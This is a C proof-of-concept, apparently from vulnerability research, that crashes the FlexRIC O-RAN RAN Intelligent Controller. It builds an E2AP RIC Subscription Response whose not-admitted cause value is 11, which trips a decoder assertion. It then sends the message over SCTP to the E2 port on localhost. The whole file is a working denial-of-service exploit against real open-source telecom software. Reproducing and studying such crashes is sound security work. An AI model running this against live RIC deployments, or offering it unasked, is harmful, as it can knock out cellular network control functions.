/* PB1-SIM-002 v3: Crash at e2ap_msg_dec_asn.c:685
 * Uses FlexRIC's own encoder (e2ap_enc_subscription_response_asn_pdu) to build
 * the PDU, then patches cause.ricRequest to 11 post-construction but pre-encoding.
 * This guarantees PER compatibility with the RIC decoder.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>

#include "E2AP-PDU.h"
#include "SuccessfulOutcome.h"
#include "RICsubscriptionResponse.h"
#include "ProtocolIE-SingleContainer.h"
#include "RICaction-Admitted-Item.h"
#include "RICaction-NotAdmitted-Item.h"
#include "Cause.h"

/* FlexRIC internal types for the encoder */
#include "../../src/lib/e2ap/v2_03/e2ap_types/ric_subscription_response.h"

#define E2AP_PPID 18

/* Declared in FlexRIC's encoder */
extern E2AP_PDU_t* e2ap_enc_subscription_response_asn_pdu(const ric_subscription_response_t* sr);

static byte_array_t e2ap_enc_pdu(E2AP_PDU_t* pdu) {
    uint8_t buf[8192];
    asn_enc_rval_t er = asn_encode_to_buffer(NULL, ATS_ALIGNED_BASIC_PER,
                                              &asn_DEF_E2AP_PDU, pdu,
                                              buf, sizeof(buf));
    byte_array_t ba = {0};
    if (er.encoded > 0) {
        ba.len = (er.encoded + 7) / 8;
        ba.buf = malloc(ba.len);
        memcpy(ba.buf, buf, ba.len);
    }
    return ba;
}

int main(void) {
    /* Build a subscription response with 1 admitted, 1 not-admitted using
     * FlexRIC's own types so the encoder produces correct PER. */
    ric_subscription_response_t sr = {0};
    sr.ric_id.ric_req_id = 1021;
    sr.ric_id.ric_inst_id = 0;
    sr.ric_id.ran_func_id = 2;

    sr.len_admitted = 1;
    sr.admitted = calloc(1, sizeof(ric_action_admitted_t));
    sr.admitted[0].ric_act_id = 0;

    sr.len_na = 1;
    sr.not_admitted = calloc(1, sizeof(ric_action_not_admitted_t));
    sr.not_admitted[0].ric_act_id = 1;
    sr.not_admitted[0].cause.present = CAUSE_RICREQUEST;
    sr.not_admitted[0].cause.ricRequest = 11; /* exceeds assert(< 11) */

    E2AP_PDU_t* pdu = e2ap_enc_subscription_response_asn_pdu(&sr);
    if (!pdu) {
        fprintf(stderr, "PDU construction failed\n");
        return 1;
    }

    byte_array_t ba = e2ap_enc_pdu(pdu);
    if (ba.len == 0) {
        fprintf(stderr, "PER encode failed\n");
        ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
        return 1;
    }
    printf("Encoded %zu PER bytes\n", ba.len);
    ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);

    /* Send via SCTP to the RIC E2 port */
    int fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (fd < 0) { perror("socket"); return 1; }

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(36421);
    inet_pton(AF_INET, "127.0.0.1", &addr.sin_addr);

    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect"); close(fd); return 1;
    }
    printf("Connected to RIC\n");

    int ret = sctp_sendmsg(fd, ba.buf, ba.len, NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    if (ret < 0) { perror("sctp_sendmsg"); close(fd); return 1; }
    printf("Sent %d bytes\n", ret);

    free(ba.buf);
    free(sr.admitted);
    free(sr.not_admitted);
    usleep(2000000);
    close(fd);
    return 0;
}
